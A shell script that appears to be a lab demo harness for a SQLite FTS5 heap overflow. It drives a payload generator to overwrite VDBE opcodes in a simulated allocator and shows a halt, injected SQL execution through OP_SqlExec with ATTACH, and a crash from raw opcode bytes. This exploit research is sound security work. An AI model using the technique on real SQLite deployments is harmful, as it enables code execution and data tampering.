#!/bin/sh
# Lab demo: CVE-2026-154740 overflow (FTS5 merge, nSpace=1024) overwrites the
# live Vdbe aOp array of the FTS5 internal statement next to `out` in the XZone
# tiny chunk, injecting 2 full VdbeOps and 6 bytes of a 3rd op's P4.
# Needs the XZone lab binary from agents/xzone-exploit (built if absent).
# Linux x86_64 only; SQLite 3.54.0; no device.
set -e
HERE=$(cd "$(dirname "$0")" && pwd)
WORK=${WORK:-/tmp/vdbe-target-demo}
SQLITE=${SQLITE:-/tmp/heap-prim/sqlite3_354}
SIM=${SIM:-$WORK/sim_xz}
RUN="$WORK/run"
mkdir -p "$RUN"

if [ ! -x "$SIM" ]; then
  echo "== building sim_xz (agents/xzone-exploit/build.sh) in $WORK"
  WORK="$WORK" sh "$HERE/../xzone-exploit/build.sh" >/dev/null
fi
ADDR=$(nm "$SIM" | awk '$3=="xz_fake_leaf"{print "0x"$1}')
echo "xz_fake_leaf @ $ADDR"

echo "== 1) ctrl: op0=Init(op0 original), op1=Noop, op2=Integer -> baseline rc=0"
python3 "$HERE/gen_vdbe.py" "$RUN/ctrl.db" --mode ctrl --sqlite "$SQLITE" >/dev/null
"$SIM" run "$RUN/ctrl.db" "$RUN/out_ctrl.db" 2>/dev/null | head -1

echo "== 2) halt: op0=OP_Halt -> controlled, rc=0 (no crash)"
python3 "$HERE/gen_vdbe.py" "$RUN/halt.db" --mode halt --sqlite "$SQLITE" >/dev/null
"$SIM" run "$RUN/halt.db" "$RUN/out_halt.db" 2>/dev/null | head -1

echo "== 3) sqlexec: op0=OP_SqlExec(p4=known address $ADDR), p4type=P4_STATIC"
python3 "$HERE/gen_vdbe.py" "$RUN/sqlexec.db" --mode sqlexec --sqlptr "$ADDR" --sqlite "$SQLITE" >/dev/null
printf "SELECT 1" > "$RUN/sql.bin"
echo -n "   SQL='SELECT 1' -> "
XZ_FAKE_FILE="$RUN/sql.bin" "$SIM" run "$RUN/sqlexec.db" "$RUN/out_sql1.db" 2>/dev/null | head -1
printf "ATTACH '%s/proof_attach.db' AS zz" "$RUN" > "$RUN/sql.bin"
echo -n "   SQL=ATTACH(...) -> "
set +e
XZ_FAKE_FILE="$RUN/sql.bin" "$SIM" run "$RUN/sqlexec.db" "$RUN/out_sql2.db" 2>/dev/null | head -1
set -e

echo "== 4) raw op0 bytes 03 41 41 ... -> SIGSEGV (rc=139 expected): op0 executed"
python3 "$HERE/gen_vdbe.py" "$RUN/raw.db" --mode raw --raw-hex 03414141414141414141414141414141 --sqlite "$SQLITE" >/dev/null
set +e
"$SIM" run "$RUN/raw.db" "$RUN/out_raw.db" >/dev/null 2>&1
rc=$?
set -e
echo "   raw op0 exit status: $rc (139 expected)"
test "$rc" -eq 139
echo "demo OK"
